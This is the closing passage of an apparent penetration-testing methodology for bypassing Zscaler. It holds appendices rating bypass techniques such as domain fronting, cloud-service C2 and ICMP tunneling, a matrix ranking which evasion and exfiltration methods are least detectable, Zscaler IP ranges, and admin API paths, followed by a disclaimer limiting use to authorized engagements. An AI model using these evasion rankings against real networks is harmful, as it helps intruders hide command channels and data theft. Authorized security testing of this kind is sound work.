| ICMP tunneling | ✅ HIGH | ⚠️ MED | ✅ HIGH | ⚠️ MED |
| SSH (port 22) | ✅ HIGH | ❌ LOW | ✅ HIGH | ⚠️ MED |
| Domain fronting | ✅ HIGH | ✅ HIGH | ✅ HIGH | ✅ HIGH |
| Cloud service C2 | ✅ HIGH | ✅ HIGH | ✅ HIGH | ✅ HIGH |
| Trusted net spoof | ✅ HIGH | ✅ HIGH | N/A | N/A |
| WebSocket tunnel | ✅ HIGH | ✅ HIGH | ✅ HIGH | ✅ HIGH |
| Non-HTTP ports | ✅ HIGH | ❌ LOW | ✅ HIGH | ⚠️ MED |
| IPv6 | ✅ HIGH | ⚠️ MED | ✅ HIGH | ⚠️ MED |

## Appendix B: Detection Risk Matrix

| Technique | Risk | Notes |
|-----------|:---:|-------|
| PAC file retrieval | 🟢 LOW | Normal client behavior |
| SSL cert analysis | 🟢 LOW | Normal TLS handshakes |
| Cloud service C2 | 🟢 LOW | Traffic to trusted SaaS |
| Encrypted exfil | 🟢 LOW | Looks like normal HTTPS |
| Domain fronting | 🟡 MED | Host header mismatch detection |
| DNS tunneling | 🟡 MED | Depends on DNS Control config |
| ICMP tunneling | 🟡 MED | Unusual sustained ICMP |
| Trusted net spoof | 🟡 MED | Location anomaly detection |
| Client Connector disable | 🔴 HIGH | Immediately visible in admin portal |
| Admin portal attacks | 🔴 HIGH | Auth failures logged |

## Appendix C: Zscaler IP Ranges

```bash
# Published IP ranges (verify before engagement):
curl -s "https://config.zscaler.com/api/getProperties?cloud=zscaler.net" | jq .

# Known major ranges:
# 104.129.192.0/20    136.226.0.0/16     165.225.0.0/17
# 128.177.112.0/20    137.83.128.0/18    170.85.0.0/17
# 147.161.128.0/17    185.46.212.0/22    199.168.148.0/22
```

## Appendix D: Common Admin Portal API Paths

```
/api/v1/authenticatedSession    # Auth
/api/v1/adminUsers              # Admin users
/api/v1/urlFilteringRules       # URL filtering
/api/v1/firewallRules           # Firewall rules
/api/v1/sslInspectionRules      # SSL inspection
/api/v1/dlpDictionaries         # DLP dictionaries
/api/v1/urlCategories           # URL categories
/api/v1/locations               # Locations
/api/v1/vpnCredentials          # VPN creds
/api/v1/trafficForwardingRules  # Forwarding rules
/api/v1/status/activate         # Activate changes
/api/v1/auditlogEntryReport     # Audit logs
```

---

> **Disclaimer:** This methodology is for authorized penetration testing only. All techniques must be used within the scope of a signed engagement agreement. Unauthorized access to computer systems is illegal.

*Built by Hex 🔮 — 2026-03-30*
